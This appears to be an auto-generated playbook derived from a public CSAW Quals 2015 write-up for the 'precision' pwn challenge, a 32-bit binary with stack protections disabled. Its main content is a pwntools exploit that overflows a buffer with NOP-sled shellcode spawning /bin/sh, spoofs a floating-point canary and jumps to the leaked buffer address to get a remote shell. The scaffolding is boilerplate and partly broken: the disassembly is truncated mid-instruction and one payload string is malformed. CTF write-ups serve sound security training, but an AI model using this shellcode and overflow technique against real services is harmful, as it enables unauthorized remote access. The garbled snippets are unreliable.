# sudhackar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3871DA262D0F640`
> Repository: ByteBandits/writeups
> Original path: csaw-quals-2015/pwn/precision/sudhackar/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/csaw-quals-2015/pwn/precision/sudhackar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** CSAW Quals 2015
**Difficulty:** 

## Description

Public csaw quals 2015 write-up for sudhackar.

## Concept

Reproduce the documented solution for sudhackar and recover the flag.

## Objective

Reproduce the documented solution for sudhackar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/4 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec, objdump, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
file precision_a8f6f0590c177948fe06c76a1831e650
precision_a8f6f0590c177948fe06c76a1831e650: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=929fc6f283d6f6c3c039ee19bc846e927103ebcd, not stripped
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
0x0804851d :	push   ebp
   0x0804851e :	mov    ebp,esp
   0x08048520 :	and    esp,0xfffffff0
   0x08048523 :	sub    esp,0xa0
   0x08048529 :	fld    QWORD PTR ds:0x8048690
   0x0804852f :	fstp   QWORD PTR [esp+0x98]
   0x08048536 :	mov    eax,ds:0x804a040
   0x0804853b :	mov    DWORD PTR [esp+0xc],0x0
   0x08048543 :	mov    DWORD PTR [esp+0x8],0x2
   0x0804854b :	mov    DWORD PTR [esp+0x4],0x0
   0x08048553 :	mov    DWORD PTR [esp],eax
   0x08048556 :	call   0x8048400 
   0x0804855b :	lea    eax,[esp+0x18]
   0x0804855f :	mov    DWORD PTR [esp+0x4],eax
   0x08048563 :	mov    DWORD PTR [esp],0x8048678
   0x0804856a :	call   0x80483b0 
   0x0804856f :	lea    eax,[esp+0x18]
   0x08048573 :	mov    DWORD PTR [esp+0x4],eax
   0x08048577 :	mov    DWORD PTR [esp],0x8048682
   0x0804857e :	call   0x8048410 
   0x08048583 :	fld    QWORD PTR [esp+0x98]
   0x0804858a :	fld    QWORD PTR ds:0x8048690
   0x08048590 :	fucomip st,st(1)
   0x08048592 :	fstp   st(0)
   0x08048594 :	jp     0x80485a9 
   0x08048596 :	fl

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
./precision_a8f6f0590c177948fe06c76a1831e650
Buff: 0xff947f78
AAAA
Got AAAA
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
gdb-peda$ checksec
CANARY    : disabled
FORTIFY   : disabled
NX        : disabled
PIE       : disabled
RELRO     : Partial
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from pwn import *
#s=process("./precision")
s=remote('{target_ip}',1259)
a=s.recvline()
addr=p32(int(a.split()[1],16))
print a
payload="\x90'*(128-36)+'\x83\xec\x7f\x31\xc0\x50\x68\x2f\x2f"
payload+="\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x89\xe2\x53"
payload+='\x89\xe1\x04\x05\x04\x06\xcd\x80\xb0\x01\x31\xdb\xcd\x80'
payload+='\x47\x5a\x31\xa5'[::-1]+'\x40\x50\x15\x55'[::-1]+'A'*(12)
s.send(payload+addr)
s.interactive()
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** $ id
uid=1001(ctf) gid=1001(ctf) groups=1001(ctf)
$ cat flag

## Source

- Repository: `ByteBandits/writeups`
- Path: `csaw-quals-2015/pwn/precision/sudhackar/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/csaw-quals-2015/pwn/precision/sudhackar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
